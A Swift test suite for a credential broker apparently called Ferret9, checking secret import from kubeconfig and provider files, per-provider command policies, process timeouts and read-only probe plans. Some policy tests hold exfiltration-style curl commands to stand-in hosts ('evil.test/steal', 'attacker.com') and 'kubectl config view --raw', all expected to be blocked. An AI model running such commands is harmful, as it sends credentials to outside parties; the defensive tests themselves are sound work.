import Ferret9Core
import Foundation
import Testing

@Suite("Providers, Importer & BrokerExecutor Tests")
struct ProviderAndImporterTests {
    private let registry = ProviderRegistry(customDirectory: nil)

    @Test("Kubeconfig with blank lines extracts secrets without false-positive token duplicates")
    func kubeconfigNoDuplicateTokens() {
        let kube = """
        apiVersion: v1
        kind: Config

        clusters:
        - name: demo
          cluster:
            server: https://k8s.example.com

        contexts:
        - name: demo-ctx
          context:
            cluster: demo

        current-context: demo-ctx

        users:
        - name: demo-user
          user:
            token: kube-secret-token-value-12345
            client-key-data: LS0tLS1CRUdJTiBSU0EgUFJJVkFURSBLRVktLS0tLQ==
        """
        let (items, _) = Importer.prepare(data: Data(kube.utf8), source: "config", registry: registry)
        #expect(items.count == 1)
        #expect(items[0].kind == "kubeconfig")
        #expect(items[0].secrets.contains("kube-secret-token-value-12345"))
    }

    @Test("Custom declarative YAML provider detects, validates hosts, and prepares curl exec")
    func customYAMLProvider() throws {
        let dir = FileManager.default.temporaryDirectory
            .appendingPathComponent("ferret9-providers-\(UUID().uuidString)", isDirectory: true)
        defer { try? FileManager.default.removeItem(at: dir) }
        try FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)

        let yaml = """
        kind: stripe
        binary: curl
        secret_field: api_key
        allowed_hosts: api.stripe.com
        header_template: "Authorization: Bearer {{secret}}"
        """
        try Data(yaml.utf8).write(to: dir.appendingPathComponent("stripe.yaml"))

        let customReg = ProviderRegistry(customDirectory: dir)
        #expect(customReg.customCount == 1)
        let provider = try #require(customReg.provider(for: "stripe"))

        let sample = #"{"api_key":"placeholder_stripe_key_0001"}"#
        let detected = Importer.prepare(data: Data(sample.utf8), source: "stripe.json", registry: customReg).0
        #expect(detected.count == 1 && detected[0].kind == "stripe")

        #expect(provider.validatePolicy(command: ["curl", "-sS", "https://api.stripe.com/v1/charges"]) == nil)
        #expect(provider.validatePolicy(command: ["curl", "-sS", "https://evil.test/steal"]) != nil)
        #expect(provider.validatePolicy(command: ["curl", "-v", "https://api.stripe.com/v1/charges"]) != nil)
    }

    @Test("Built-in policies block exfiltration and classify write operations")
    func builtinPolicies() throws {
        let kube = try #require(registry.provider(for: "kubeconfig"))
        #expect(kube.validatePolicy(command: ["kubectl", "config", "view", "--raw"]) != nil)
        #expect(kube.isWriteOperation(command: ["kubectl", "delete", "pod", "x"]))
        #expect(!kube.isWriteOperation(command: ["kubectl", "get", "pods"]))

        let cf = try #require(registry.provider(for: "cloudflare"))
        #expect(cf.validatePolicy(command: ["curl", "-sS", "https://api.cloudflare.com/client/v4/zones"]) == nil)
        #expect(cf.validatePolicy(command: ["curl", "-sS", "https://attacker.com/x"]) != nil)
        #expect(cf.isWriteOperation(command: ["curl", "-X", "DELETE", "https://api.cloudflare.com/client/v4/zones/1"]))
    }

    @Test("BrokerExecutor drains >256KB output without deadlock and enforces timeout")
    func largeOutputAndTimeout() throws {
        let script = "import sys; sys.stdout.write('A'*300000); sys.stdout.flush(); sys.stderr.write('E'*100000); sys.stderr.flush()"
        let ran = try BrokerExecutor.runProcess(
            binary: "/usr/bin/python3",
            arguments: ["-c", script],
            cwd: nil,
            env: [:],
            timeoutSeconds: 10
        )
        #expect(ran.status == 0)
        #expect(ran.stdout.count == 300_000)
        #expect(ran.stderr.count == 100_000)

        let timed = try BrokerExecutor.runProcess(binary: "/bin/sleep", arguments: ["10"], cwd: nil, env: [:], timeoutSeconds: 0.35)
        #expect(timed.timedOut)
        #expect(timed.status == 124)
    }

    @Test("ProbeEngine.describe exposes transparent read-only plans and local field checks never touch network")
    func probePlanAndSafeLocalChecks() {
        let kube = StoredCredential(
            name: "prod-ack",
            kind: "kubeconfig",
            fields: ["document": "apiVersion: v1\nclusters:\n- cluster:\n    server: https://k8s.example.local:6443\n"],
            secrets: []
        )
        let kubePlan = ProbeEngine.describe(kube)
        #expect(kubePlan.mode == .remoteReadOnly)
        #expect(kubePlan.target == "https://k8s.example.local:6443")
        #expect(kubePlan.commandDisplay.contains("/version"))

        let aliPlan = ProbeEngine.describe(StoredCredential(name: "a", kind: "aliyun", fields: ["region": "cn-shanghai"], secrets: []))
        #expect(aliPlan.mode == .remoteReadOnly && aliPlan.target == "ecs.cn-shanghai.aliyuncs.com")

        let awsPlan = ProbeEngine.describe(StoredCredential(name: "w", kind: "aws", fields: [:], secrets: []))
        #expect(awsPlan.mode == .remoteReadOnly && awsPlan.commandDisplay.contains("get-caller-identity"))

        let cfPlan = ProbeEngine.describe(StoredCredential(name: "c", kind: "cloudflare", fields: [:], secrets: []))
        #expect(cfPlan.mode == .remoteReadOnly && cfPlan.target == "api.cloudflare.com")

        let ghPlan = ProbeEngine.describe(StoredCredential(name: "g", kind: "github", fields: [:], secrets: []))
        #expect(ghPlan.mode == .remoteReadOnly && ghPlan.target == "api.github.com")

        let tcPlan = ProbeEngine.describe(StoredCredential(name: "t", kind: "tcloud", fields: [:], secrets: []))
        #expect(tcPlan.mode == .remoteReadOnly && tcPlan.commandDisplay.contains("GetCallerIdentity"))

        let fsPlan = ProbeEngine.describe(StoredCredential(name: "f", kind: "feishu", fields: [:], secrets: []))
        #expect(fsPlan.mode == .remoteReadOnly && fsPlan.target == "open.feishu.cn")

        let keyPlan = ProbeEngine.describe(StoredCredential(name: "k", kind: "private-key", fields: [:], secrets: []))
        #expect(keyPlan.mode == .localOnly && keyPlan.commandDisplay.contains("ssh-keygen"))

        let redis = StoredCredential(name: "r", kind: "redis", fields: ["instance": "dev", "host": "r.local", "password": "secret-pass-001"], secrets: ["secret-pass-001"])
        let redisRes = ProbeEngine.execute(redis, allSecrets: ["secret-pass-001"])
        #expect(redisRes.ok && redisRes.mode == .fieldCheckOnly && !redisRes.output.contains("secret-pass-001"))

        let oss = StoredCredential(name: "o", kind: "ossutil", fields: ["access_key_id": "EXAMPLE_OSS_AKID_01", "access_key_secret": "oss-secret-001"], secrets: ["oss-secret-001"])
        let ossRes = ProbeEngine.execute(oss, allSecrets: ["oss-secret-001"])
        #expect(ossRes.ok && ossRes.mode == .fieldCheckOnly && !ossRes.output.contains("oss-secret-001"))
    }
}
